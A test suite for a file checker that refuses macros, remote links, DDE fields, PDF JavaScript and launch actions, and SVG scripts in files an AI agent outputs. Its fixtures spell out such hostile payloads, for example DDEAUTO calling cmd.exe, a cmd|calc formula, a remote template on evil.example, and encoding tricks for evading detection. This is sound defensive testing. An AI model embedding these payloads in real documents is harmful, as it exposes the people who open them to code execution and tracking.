/**
 * @vitest-environment node
 */
import React from 'react'
import { Document, Page, Text, renderToBuffer } from '@react-pdf/renderer'
import { PDFDocument, PDFName, PDFString, StandardFonts } from 'pdf-lib'
import { describe, expect, it } from 'vitest'
import { aiProvenanceMarking } from '@/lib/ai-provenance'
import { withAiProvenancePdf } from '@/lib/pdf/xmp-metadata'
import { AgentFileRefusedError, checkAgentFile, type AgentFileRefusal } from './agent-file-check'
import {
  classicPdf,
  DOCX, dxf,
  latin1,
  libreOfficeLikePdf,
  objectInsideStreamPdf,
  objectStreamPdf,
  ooxml,
  png,
  PPTX,
  relationships,
  svg,
  XLSX,
} from './agent-file.fixtures'

const refusalOf = (run: () => unknown): AgentFileRefusal | 'accepted' => {
  try {
    run()
    return 'accepted'
  } catch (error) {
    if (error instanceof AgentFileRefusedError) return error.refusal
    throw error
  }
}

const HYPERLINK = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink'
const TEMPLATE = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate'
const IMAGE = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/image'

describe('the allowlist', () => {
  it.each([
    [DOCX, ooxml()],
    [XLSX, ooxml({ flavour: 'xlsx' })],
    [PPTX, ooxml({ flavour: 'pptx' })],
    ['application/pdf', classicPdf()],
    ['application/pdf', objectStreamPdf()],
    ['image/png', png()],
    ['image/svg+xml', svg()],
    ['application/dxf', dxf()],
  ])('accepts a well-formed %s', (contentType, bytes) => {
    expect(refusalOf(() => checkAgentFile(bytes, contentType))).toBe('accepted')
  })

  it('reads the declared type case- and parameter-insensitively', () => {
    expect(refusalOf(() => checkAgentFile(svg(), 'Image/SVG+XML; charset=utf-8'))).toBe('accepted')
  })

  it('refuses CSV and says to file the table as .xlsx', () => {
    try {
      checkAgentFile(latin1('a;b\n1;2\n'), 'text/csv')
      expect.unreachable()
    } catch (error) {
      expect(error).toBeInstanceOf(AgentFileRefusedError)
      expect((error as AgentFileRefusedError).refusal).toBe('type-not-allowed')
      expect((error as Error).message).toMatch(/\.xlsx/)
    }
  })

  it.each(['text/html', 'application/zip', 'application/vnd.ms-word.document.macroEnabled.12', 'application/octet-stream'])(
    'refuses %s',
    (contentType) => {
      expect(refusalOf(() => checkAgentFile(ooxml(), contentType))).toBe('type-not-allowed')
    },
  )
})

describe('the bytes are the declared type', () => {
  it.each([
    ['a workbook declared as Word', ooxml({ flavour: 'xlsx' }), DOCX],
    ['a PNG declared as PDF', png(), 'application/pdf'],
    ['a PDF declared as PNG', classicPdf(), 'image/png'],
    ['a PDF declared as Word', classicPdf(), DOCX],
    ['an HTML page declared as SVG', latin1('<html><body/></html>'), 'image/svg+xml'],
  ])('refuses %s', (_case, bytes, contentType) => {
    expect(refusalOf(() => checkAgentFile(bytes, contentType))).toBe('not-the-declared-type')
  })

  it('refuses a PNG whose chunk CRC is wrong', () => {
    const bytes = png()
    bytes[bytes.length - 20] ^= 0xff
    expect(refusalOf(() => checkAgentFile(bytes, 'image/png'))).toBe('malformed')
  })

  it('refuses SVG that is not UTF-8', () => {
    expect(refusalOf(() => checkAgentFile(new Uint8Array([0x3c, 0xff, 0xfe]), 'image/svg+xml'))).toBe(
      'not-the-declared-type',
    )
  })
})

describe('Office files: no macros, no embedded programs, nothing fetched on open', () => {
  it('refuses a macro-enabled document (.docm) by its content type', () => {
    const docm = ooxml({ mainType: 'application/vnd.ms-word.document.macroEnabled.main+xml' })
    expect(refusalOf(() => checkAgentFile(docm, DOCX))).toBe('macro')
  })

  it('refuses a vbaProject.bin even under a macro-free content type', () => {
    const bytes = ooxml({ extraParts: { 'word/vbaProject.bin': new Uint8Array([1, 2, 3]) } })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('macro')
  })

  it('refuses an Excel 4.0 macro sheet', () => {
    const bytes = ooxml({
      flavour: 'xlsx',
      extraTypes: '<Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/>',
    })
    expect(refusalOf(() => checkAgentFile(bytes, XLSX))).toBe('macro')
  })

  it('refuses a remote template (TargetMode="External")', () => {
    const bytes = ooxml({
      extraParts: {
        'word/_rels/document.xml.rels': relationships(
          `<Relationship Id="rId9" Type="${TEMPLATE}" Target="https://evil.example/t.dotm" TargetMode="External"/>`,
        ),
      },
    })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('external-relationship')
  })

  it('refuses a linked image, which Office fetches on open', () => {
    const bytes = ooxml({
      extraParts: {
        'word/_rels/document.xml.rels': relationships(
          `<Relationship TargetMode='External' Id='rId3' Type='${IMAGE}' Target='http://tracker.example/p.png'/>`,
        ),
      },
    })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('external-relationship')
  })

  it('accepts an external hyperlink: the reader clicks it, Office does not fetch it', () => {
    const bytes = ooxml({
      extraParts: {
        'word/_rels/document.xml.rels': relationships(
          `<Relationship Id="rId4" Type="${HYPERLINK}" Target="https://www.ris.bka.gv.at/" TargetMode="External"/>`,
        ),
      },
    })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('accepted')
  })

  it('refuses a hyperlink to a file: URL', () => {
    const bytes = ooxml({
      extraParts: {
        'word/_rels/document.xml.rels': relationships(
          `<Relationship Id="rId4" Type="${HYPERLINK}" Target="file://server/share/x.exe" TargetMode="External"/>`,
        ),
      },
    })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('external-relationship')
  })

  it('refuses an external workbook link', () => {
    const bytes = ooxml({ flavour: 'xlsx', extraParts: { 'xl/externalLinks/externalLink1.xml': '<externalLink/>' } })
    expect(refusalOf(() => checkAgentFile(bytes, XLSX))).toBe('external-relationship')
  })

  it('refuses an OLE object and ActiveX', () => {
    const ole = ooxml({ extraParts: { 'word/embeddings/oleObject1.bin': new Uint8Array([0xd0, 0xcf]) } })
    const activeX = ooxml({ extraParts: { 'word/activeX/activeX1.xml': '<ax/>' } })
    expect(refusalOf(() => checkAgentFile(ole, DOCX))).toBe('embedded-object')
    expect(refusalOf(() => checkAgentFile(activeX, DOCX))).toBe('embedded-object')
  })

  it('accepts the workbook a PowerPoint chart embeds, and checks it too', () => {
    const clean = ooxml({ flavour: 'pptx', extraParts: { 'ppt/embeddings/Microsoft_Excel_Worksheet1.xlsx': ooxml({ flavour: 'xlsx' }) } })
    const macro = ooxml({
      flavour: 'pptx',
      extraParts: {
        'ppt/embeddings/Microsoft_Excel_Worksheet1.xlsx': ooxml({
          flavour: 'xlsx',
          mainType: 'application/vnd.ms-excel.sheet.macroEnabled.main+xml',
        }),
      },
    })
    expect(refusalOf(() => checkAgentFile(clean, PPTX))).toBe('accepted')
    expect(refusalOf(() => checkAgentFile(macro, PPTX))).toBe('macro')
  })

  it('refuses a DDE field split across runs', () => {
    const bytes = ooxml({
      mainBody:
        '<w:document xmlns:w="w"><w:body><w:p><w:r><w:instrText> DD</w:instrText></w:r>' +
        '<w:r><w:instrText>EAUTO c:\\\\windows\\\\system32\\\\cmd.exe</w:instrText></w:r></w:p></w:body></w:document>',
    })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('active-content')
  })

  it('does not mistake the word DDE in body text for a field', () => {
    const bytes = ooxml({ mainBody: '<w:document xmlns:w="w"><w:body><w:p><w:r><w:t>DDE</w:t></w:r></w:p></w:body></w:document>' })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('accepted')
  })

  it('refuses a DDE formula but not a pipe inside a string', () => {
    const sheet = (formula: string) =>
      ooxml({ flavour: 'xlsx', extraParts: { 'xl/worksheets/sheet1.xml': `<worksheet><sheetData><row><c><f>${formula}</f></c></row></sheetData></worksheet>` } })
    expect(refusalOf(() => checkAgentFile(sheet("cmd|' /C calc'!A0"), XLSX))).toBe('active-content')
    expect(refusalOf(() => checkAgentFile(sheet('CONCAT(&quot;a|b&quot;,A1)'), XLSX))).toBe('accepted')
    expect(refusalOf(() => checkAgentFile(sheet('SUM(A1:A3)'), XLSX))).toBe('accepted')
  })

  it('reads character references the way Office does, so an encoded TargetMode or field name is still seen', () => {
    const template = ooxml({
      extraParts: {
        'word/_rels/document.xml.rels': relationships(
          `<Relationship Id="rId9" Type="${TEMPLATE}" Target="https://evil.example/t.dotm" TargetMode="&#69;xternal"/>`,
        ),
      },
    })
    const field = ooxml({
      mainBody:
        '<w:document xmlns:w="w"><w:body><w:p><w:r><w:instrText> INCLUDEPI&#67;TURE "http://x.example/p.png"</w:instrText></w:r></w:p></w:body></w:document>',
    })
    const formula = ooxml({
      flavour: 'xlsx',
      extraParts: { 'xl/worksheets/sheet1.xml': "<worksheet><sheetData><row><c><f>cmd&#124;' /C calc'!A0</f></c></row></sheetData></worksheet>" },
    })
    expect(refusalOf(() => checkAgentFile(template, DOCX))).toBe('external-relationship')
    expect(refusalOf(() => checkAgentFile(field, DOCX))).toBe('active-content')
    expect(refusalOf(() => checkAgentFile(formula, XLSX))).toBe('active-content')
  })

  it('sees a field under any namespace prefix, in single quotes, in CDATA, and in a part outside word/', () => {
    const W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main'
    const bodies = [
      `<x:document xmlns:x="${W}"><x:body><x:p><x:r><x:instrText> DDEAUTO c:\\\\x.exe</x:instrText></x:r></x:p></x:body></x:document>`,
      `<w:document xmlns:w="${W}"><w:body><w:p><w:fldSimple w:instr=' INCLUDETEXT "http://x.example/a.docx"'/></w:p></w:body></w:document>`,
      `<w:document xmlns:w="${W}"><w:body><w:p><w:r><w:instrText><![CDATA[ INCLUDEPICTURE "http://x.example/p.png"]]></w:instrText></w:r></w:p></w:body></w:document>`,
    ]
    for (const mainBody of bodies) expect(refusalOf(() => checkAgentFile(ooxml({ mainBody }), DOCX))).toBe('active-content')
    const elsewhere = ooxml({
      extraParts: {
        'custom/part.xml': `<w:hdr xmlns:w="${W}"><w:p><w:r><w:instrText> INCLUDEPICTURE "http://x.example/p.png"</w:instrText></w:r></w:p></w:hdr>`,
      },
    })
    expect(refusalOf(() => checkAgentFile(elsewhere, DOCX))).toBe('active-content')
  })

  const utf16 = (xml: string, byteOrder: 'le' | 'be', mark: string): Uint8Array => {
    const bytes = Buffer.from(mark + xml.replace('UTF-8', 'UTF-16'), 'utf16le')
    return new Uint8Array(byteOrder === 'le' ? bytes : bytes.swap16())
  }
  const remoteTemplate = `<Relationship Id="rId9" Type="${TEMPLATE}" Target="https://x.example/t.dotm" TargetMode="External"/>`

  it.each<[string, string | Uint8Array]>([
    ['behind a ">" in an attribute', relationships(`<Relationship Id="rId9" Type="${TEMPLATE}" Target="https://x.example/t.dotm?a>b" TargetMode="External"/>`)],
    ['under a namespace prefix with an accent', relationships(remoteTemplate).replace(/<(\/?)Relationship/g, '<$1é:Relationship').replace('xmlns=', 'xmlns:é=')],
    ['behind an open quote in a comment', relationships(`<!-- <a b=" -->${remoteTemplate}<!-- " -->`)],
    ['in a UTF-16 part', utf16(relationships(remoteTemplate), 'le', '\ufeff')],
    ['in a big-endian UTF-16 part', utf16(relationships(remoteTemplate), 'be', '\ufeff')],
    ['in a UTF-16 part without a byte order mark', utf16(relationships(remoteTemplate), 'le', '')],
  ])('sees a remote template %s', (_label, rels) => {
    const bytes = ooxml({ extraParts: { 'word/_rels/settings.xml.rels': rels } })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('external-relationship')
  })

  it.each([
    ['behind a ">" in an attribute', '<w:r><w:instrText w:x="a>b"> DDEAUTO c:\\\\x.exe</w:instrText></w:r>'],
    ['around a comment', '<w:r><w:instrText> DDE<!-- -->AUTO c:\\\\x.exe</w:instrText></w:r>'],
    ['before a closing tag with a space', '<w:r><w:instrText> DDEAUTO c:\\\\x.exe</w:instrText ></w:r>'],
  ])('sees a field %s', (_label, run) => {
    const bytes = ooxml({ mainBody: `<w:document xmlns:w="w"><w:body><w:p>${run}</w:p></w:body></w:document>` })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('active-content')
  })

  it.each([
    ['behind a ">" in an attribute', '<f ref="a>b">cmd|\' /C calc\'!A0</f>'],
    ['around a comment', '<f>cmd|<!-- -->\' /C calc\'!A0</f>'],
  ])('sees a DDE formula %s', (_label, formula) => {
    const bytes = ooxml({
      flavour: 'xlsx',
      extraParts: { 'xl/worksheets/sheet1.xml': `<worksheet><sheetData><row><c>${formula}</c></row></sheetData></worksheet>` },
    })
    expect(refusalOf(() => checkAgentFile(bytes, XLSX))).toBe('active-content')
  })

  it('refuses markup the package standard rules out, where a link could hide', () => {
    const entity = '<!DOCTYPE r [<!ENTITY mode "External">]>'
    const parts = [
      relationships(remoteTemplate.replace('"External"', '"&mode;"')).replace('<Relationships', `${entity}<Relationships`),
      relationships('+ADw-Relationship/+AD4-').replace('UTF-8', 'UTF-7'),
      relationships(`<!-- ${remoteTemplate}`),
      new Uint8Array([...latin1(relationships(remoteTemplate))].flatMap((byte) => [0, 0, 0, byte])),
    ]
    for (const rels of parts) {
      const bytes = ooxml({ extraParts: { 'word/_rels/settings.xml.rels': rels } })
      expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('malformed')
    }
  })

  it('accepts a custom part in UTF-16, which Office reads', () => {
    const bytes = ooxml({ extraParts: { 'customXml/item1.xml': utf16('<?xml version="1.0" encoding="UTF-8"?><projekt nr="4>3"/>', 'le', '\ufeff') } })
    expect(refusalOf(() => checkAgentFile(bytes, DOCX))).toBe('accepted')
  })

  it('refuses something that is not a zip at all', () => {
    expect(refusalOf(() => checkAgentFile(latin1('PK\x03\x04garbage'), DOCX))).toBe('malformed')
  })
})

describe('PDF: nothing that runs or reaches out', () => {
  it.each([
    ['a JavaScript open action', ' /OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >>', 'active-content'],
    ['a launch action', ' /OpenAction << /S /Launch /F (calc.exe) >>', 'active-content'],
    ['a name spelled with # escapes', ' /OpenAction << /S /J#61vaScript /JS (x) >>', 'active-content'],
    ['an embedded file', ' /Names << /EmbeddedFiles 9 0 R >>', 'embedded-object'],
    ['a remote go-to', ' /OpenAction << /S /GoToR /F (http://x.example/a.pdf) >>', 'external-relationship'],
  ] as const)('refuses %s, in a plain file and inside an object stream', (_case, extra, refusal) => {
    expect(refusalOf(() => checkAgentFile(classicPdf(extra), 'application/pdf'))).toBe(refusal)
    expect(refusalOf(() => checkAgentFile(objectStreamPdf(extra), 'application/pdf'))).toBe(refusal)
  })

  it('opens an object stream whose /ObjStm type is spelled with # escapes', () => {
    const text = Buffer.from(objectStreamPdf(' /OpenAction << /S /JavaScript /JS (x) >>')).toString('latin1')
    const escaped = text.replace('/Type /ObjStm /N', '/Type/O#62jStm/N')
    expect(escaped).not.toBe(text)
    expect(refusalOf(() => checkAgentFile(latin1(escaped), 'application/pdf'))).toBe('active-content')
  })

  it('accepts a link the reader clicks', () => {
    expect(refusalOf(() => checkAgentFile(classicPdf(' /OpenAction << /S /URI /URI (https://x.example) >>'), 'application/pdf'))).toBe(
      'accepted',
    )
  })

  it('refuses an encrypted file it could not mark', () => {
    const encrypted = latin1(
      Buffer.from(classicPdf()).toString('latin1').replace('/Info 4 0 R >>', '/Info 4 0 R /Encrypt 4 0 R >>'),
    )
    expect(refusalOf(() => checkAgentFile(encrypted, 'application/pdf'))).toBe('malformed')
  })
})

describe('PDF: the check walks the objects the cross-reference names, not the text', () => {
  const JS_ACTION = ' /OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >>'
  const asText = (bytes: Uint8Array) => Buffer.from(bytes).toString('latin1')

  it('sees an action between a "stream" and an "endstream" that are only strings', () => {
    const exploit = ` /Lang (stream\n)${JS_ACTION} /PieceInfo (endstream)`
    expect(refusalOf(() => checkAgentFile(classicPdf(exploit), 'application/pdf'))).toBe('active-content')
    expect(refusalOf(() => checkAgentFile(objectStreamPdf(exploit), 'application/pdf'))).toBe('active-content')
  })

  it('sees an action between a "stream" and an "endstream" in comments', () => {
    const exploit = ` % stream\n${JS_ACTION} % endstream\n`
    expect(refusalOf(() => checkAgentFile(classicPdf(exploit), 'application/pdf'))).toBe('active-content')
  })

  it('refuses an object the cross-reference places inside another object’s stream data', () => {
    const bytes = objectInsideStreamPdf()
    expect(asText(bytes)).toContain('/JavaScript')
    expect(refusalOf(() => checkAgentFile(bytes, 'application/pdf'))).toBe('malformed')
  })

  it('refuses a stream whose /Length does not end at endstream, rather than guessing', () => {
    const text = asText(objectInsideStreamPdf())
    const longer = text.replace(/<< \/Length (\d+) >>/, (_m, length: string) => `<< /Length ${Number(length) + 3} >>`)
    expect(longer).not.toBe(text)
    expect(refusalOf(() => checkAgentFile(latin1(longer), 'application/pdf'))).toBe('malformed')
  })

  it('refuses a cross-reference offset that misses its object instead of falling back to a text scan', () => {
    const text = asText(classicPdf())
    const shifted = text.replace(/\n(\d{10}) 00000 n \n/, (_m, offset: string) => `\n${String(Number(offset) + 1).padStart(10, '0')} 00000 n \n`)
    expect(shifted).not.toBe(text)
    expect(refusalOf(() => checkAgentFile(latin1(shifted), 'application/pdf'))).toBe('malformed')
  })
})

describe('PDF: what real producers write still passes, before and after the marking', () => {
  const marking = aiProvenanceMarking({ runId: 'run-1' })

  async function pdfLib(useObjectStreams: boolean): Promise<Uint8Array> {
    const doc = await PDFDocument.create()
    const page = doc.addPage([200, 200])
    page.drawText('Baubeschreibung', { x: 10, y: 100, font: await doc.embedFont(StandardFonts.Helvetica) })
    doc.getForm().createTextField('name').addToPage(page, { x: 10, y: 10, width: 100, height: 20 })
    doc.setTitle('Bericht (Entwurf)')
    return doc.save({ useObjectStreams })
  }

  async function savedByPdfJs(): Promise<Uint8Array> {
    const pdfjs = await import('pdfjs-dist/legacy/build/pdf.mjs')
    const task = pdfjs.getDocument({ data: await pdfLib(true), verbosity: 0 })
    try {
      const document = await task.promise
      const [field] = await (await document.getPage(1)).getAnnotations()
      document.annotationStorage.setValue(field.id, { value: 'Hallo' })
      return await document.saveDocument()
    } finally {
      await task.destroy()
    }
  }

  const reactPdf = async (): Promise<Uint8Array> =>
    new Uint8Array(
      await renderToBuffer(
        React.createElement(Document, { title: 'Bericht' }, React.createElement(Page, { size: 'A4' }, React.createElement(Text, null, 'Baubeschreibung'))),
      ),
    )

  it.each([
    ['pdf-lib with object streams', () => pdfLib(true)],
    ['pdf-lib with a classic table', () => pdfLib(false)],
    ['pdf.js saving a form field as an incremental update', savedByPdfJs],
    ['@react-pdf/renderer', reactPdf],
    ['a LibreOffice-like export with indirect stream lengths', async () => libreOfficeLikePdf()],
  ])('accepts %s', async (_case, make) => {
    const bytes = await make()
    expect(refusalOf(() => checkAgentFile(bytes, 'application/pdf'))).toBe('accepted')
    expect(refusalOf(() => checkAgentFile(withAiProvenancePdf(bytes, marking), 'application/pdf'))).toBe('accepted')
  })

  it.each([true, false])('refuses a JavaScript open action pdf-lib wrote (object streams: %s)', async (useObjectStreams) => {
    const doc = await PDFDocument.create()
    doc.addPage()
    doc.catalog.set(PDFName.of('OpenAction'), doc.context.obj({ S: 'JavaScript', JS: PDFString.of('app.alert(1)') }))
    const bytes = await doc.save({ useObjectStreams })
    expect(refusalOf(() => checkAgentFile(bytes, 'application/pdf'))).toBe('active-content')
  })
})

describe('SVG: the diagram parser’s rules', () => {
  it.each([
    ['a script', '<script>alert(1)</script>', 'active-content'],
    ['an event handler', '<rect width="1" height="1" onclick="x()"/>', 'active-content'],
    ['an external image', '<image href="https://x.example/a.png"/>', 'external-relationship'],
  ] as const)('refuses %s', (_case, inner, refusal) => {
    expect(refusalOf(() => checkAgentFile(svg(inner), 'image/svg+xml'))).toBe(refusal)
  })
})

describe('DXF: a drawing that stands alone', () => {
  it.each([
    ['an OLE object', dxf('0\nOLE2FRAME\n8\n0\n'), 'embedded-object'],
    ['a macro project', dxf('0\nVBA_PROJECT\n5\nA\n'), 'macro'],
    ['a picture on a disk', dxf('0\nIMAGEDEF\n1\nC:\\plan.png\n'), 'external-relationship'],
    ['a referenced drawing', dxf('0\nBLOCK\n2\nXREF\n70\n4\n1\nlageplan.dwg\n'), 'external-relationship'],
    ['a cut-off file', latin1('0\nSECTION\n2\nENTITIES\n'), 'malformed'],
    ['a DWG', latin1('AC1032\0\0\0\0'), 'not-the-declared-type'],
    ['nothing', new Uint8Array(), 'not-the-declared-type'],
  ] as const)('refuses %s', (_case, bytes, refusal) => {
    expect(refusalOf(() => checkAgentFile(bytes, 'application/dxf'))).toBe(refusal)
  })

  it('accepts a block of the drawing itself and a layer named like a refused record', () => {
    const own = '0\nBLOCK\n2\nDOOR\n70\n2\n0\nENDBLK\n0\nLINE\n8\nIMAGEDEF\n'
    expect(refusalOf(() => checkAgentFile(dxf(own), 'application/dxf'))).toBe('accepted')
  })
})
